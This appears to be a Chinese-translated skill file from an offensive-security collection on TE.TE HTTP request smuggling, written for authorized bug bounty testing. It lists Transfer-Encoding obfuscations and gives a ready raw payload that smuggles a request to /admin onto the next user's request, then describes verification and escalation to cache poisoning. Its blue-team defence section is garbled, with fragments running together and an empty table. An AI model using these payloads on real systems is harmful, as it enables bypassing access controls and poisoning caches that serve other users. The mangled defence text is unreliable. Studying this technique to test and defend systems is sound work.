---
name: http-request-smuggling-te-te
title: HTTP 请求走私（TE.TE）
description: 利用结合了 Transfer-Encoding 漏洞（TE.TE）的高级 HTTP 请求走私。通过混淆 Transfer-Encoding 头，攻击者强制前端代理（以一种方式处理请求）与后端服务器（以另一种方式处理请求）之间产生不同步，从而走私恶意请求以绕过安全控制或污染缓存。
platforms: [all]
severity_hint: 按实际影响评估（原难度：expert）
tags: [web-security, http-request-smuggling, te-te, burp-suite, bug-hunting, cache-poisoning]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/web-vulnerabilities/http-request-smuggling-te-te/SKILL.md
license: Apache-2.0
author: CyberSkills-Elite
---

# HTTP 请求走私（TE.TE）

## 使用场景
- 当审计采用反向代理、负载均衡器或 CDN（前端）置于实际应用服务器（后端）之前的现代 Web 架构时。
- 当标准的 CL.TE 或 TE.CL 请求走私向量失败，因为两台服务器都支持 `Transfer-Encoding: chunked` 头时。
- 用于实现严重级影响，例如绕过前端 IP 限制、Web 应用防火墙（WAF），或执行毁灭性的 Web 缓存投毒攻击。


## 前置条件
- 来自漏洞赏金项目的授权范围与目标 URL
- 已配置浏览器代理的 Burp Suite Professional（或 Community）
- 熟悉 OWASP Top 10 与常见 Web 漏洞类别
- 用于模糊测试与枚举的 SecLists 字典

## 工作流程

### 阶段 1：理解 TE.TE 走私（概念）

```text
# 概念：正常情况下，HTTP 请求是被安全分隔的。
# 在请求走私中，我们发送 *一个* 在数学上具有歧义的 HTTP 请求，前端代理解释为单个请求，
# 但后端却解释为 *两个* 请求。

# TE.TE（Transfer-Encoding / Transfer-Encoding）发生在*前前端和后端*服务器
# 都支持 `Transfer-Encoding` 头的情况下。

# 攻击：我们发送一个带有 TWO（两个）`Transfer-Encoding` 头的请求，但故意混淆其中一个。
# 目标是让前端使用 `chunked` 编码处理请求，同时诱使后端忽略它（回退到 `Content-Length`），
# 或反之。
```

### 阶段 2：混淆 Transfer-Encoding 头

```http
# 我们必须找到一种一台服务器接受、而另一台拒绝的混淆技术。

# 方法 1：空格
Transfer-Encoding: chunked
Transfer-Encoding : x

# 方法 2：无效的编码名称
Transfer-Encoding: xchunked

# 方法 3：折行（历史悠久，但有时仍有效）
Transfer-Encoding:
 chunked

# 如果前端处理第一个头（chunked），而后端处理第二个头（无效/被忽略），
# 我们就实际上把该攻击转化为了标准的 TE.CL 攻击，从而实现不同步。
```

### 阶段 3：构造 TE.TE Payload

```http
# 目标：前端看到 1 个请求。后端看到 2 个请求。
# 下面是原始 HTTP 请求。（注意：\r\n 行结尾至关重要，必须完美对齐）。

POST / HTTP/1.1
Host: vulnerable-website.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 4
Transfer-Encoding: chunked
Transfer-encoding: cow

5c
GPOST /admin HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 15

x=1
0

# 解析：
# 1. 前端：处理 `Transfer-Encoding: chunked`。读取分块大小（5c 和 0），并将整个块作为一个请求转发。
# 2. 后端：忽略 `Transfer-encoding: cow`（或优先使用 `Content-Length: 4`）。
#    它只读取请求体的前 4 个字节（"5c\r\n"）。
# 3. 走私：后端将剩余数据（`GPOST /admin...`）留在其 TCP 缓冲区中。
# 4. 影响：下一个发送请求的合法用户，其请求会被无意间追加到我们走私的 `GPOST /admin` 请求之后！
```

### 阶段 4：验证与利用

```bash
# 1. 使用 Burp Suite 的 "HTTP Request Smuggler" 扩展来自动、准确地测试各种排列组合。
# 2. 要手动验证，请使用 Burp Repeater 反复发送 Payload（同时更新 Content-Length）。
# 3. 观察正常请求是否出现异常响应（例如，一个正常请求返回 403 Forbidden，因为它被追加到了走私的 `/admin` 路径之后）。
```

#### 决策点 🔀
```mermaid
flowchart TD
    A[Identify Frontend Proxy / Load Balancer] --> B[Send basic TE.TE obfuscated payloads via Burp Suite]
    B --> C{Does a timeout occur or do subsequent normal requests get anomalous responses?}
    C -->|Yes| D[TE.TE Desynchronization Confirmed! The backend is interpreting the smuggled prefix.]
    C -->|No| E[Try different obfuscation techniques (tabs, vertical tabs, capitalization, newlines)]
    D --> F[Escalate to Web Cache Poisoning by smuggling a request with a malicious Host header]
    E --> C
```


## 🔵 蓝队检测与防御
- **HTTP/2**：将前端到后端的基础设施升级为端到端安全使用 HTTP/2 **头归一化**：确保你的前端负载均衡器（例如 HAProxy、Nginx）**禁用后端连接持久化**：配置 关键概念
| 概念 | 描述 |
|---------|-------------|
## 输出格式
```
HTTP 请求走私 TE.TE — 评估报告
============================================================
目标：[目标标识]
评估人员：[操作员姓名]
日期：[评估日期]
范围：[授权范围]
MITRE ATT&CK：[相关技术 ID]

发现摘要：
  [发现 1]：[严重程度] — [简要描述]
  [发现 2]：[严重程度] — [简要描述]

详细结果：
  阶段 1：[阶段名称]
    - 结果：[结果]
    - 证据：[截图/日志引用]
    - 影响：[业务影响评估]

  阶段 2：[阶段名称]
    - 结果：[结果]
    - 证据：[截图/日志引用]
    - 影响：[业务影响评估]

风险评级：[严重/高/中/低/信息]
建议：
  1. [立即修复步骤]
  2. [长期加固措施]
  3. [监控/检测改进]
```


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- PortSwigger：[HTTP Request Smuggling](https://portswigger.net/web-security/request-smuggling/obfuscating-te-header)
- DEF CON 27 (Albinowax)：[HTTP Desync Attacks: Request Smuggling Reborn](https://www.youtube.com/watch?v=wVzVNA230aM)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/web-vulnerabilities/http-request-smuggling-te-te/SKILL.md)
> 作者：CyberSkills-Elite；许可证：Apache-2.0
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
